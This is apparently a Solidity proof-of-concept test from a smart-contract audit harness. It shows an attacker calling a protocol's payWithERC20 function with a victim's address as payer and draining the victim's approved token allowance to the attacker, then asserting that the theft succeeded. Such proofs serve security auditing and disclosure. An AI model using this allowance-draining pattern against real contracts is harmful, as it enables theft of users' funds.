// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_260_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xBAD);

        uint256 amount = 100e18;

        // Fund victim before harness snapshots.
        mockToken.mint(victim, amount);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        // Admin enables the token and sets the normal agent-creation cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), amount);

        // Victim approves exactly the normal agent-creation cost.
        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        // Attacker drains the victim's allowance to themselves.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(victim), 0, "victim should be drained");
        assertEq(mockToken.balanceOf(attacker), amount, "attacker should receive funds");
    }
}
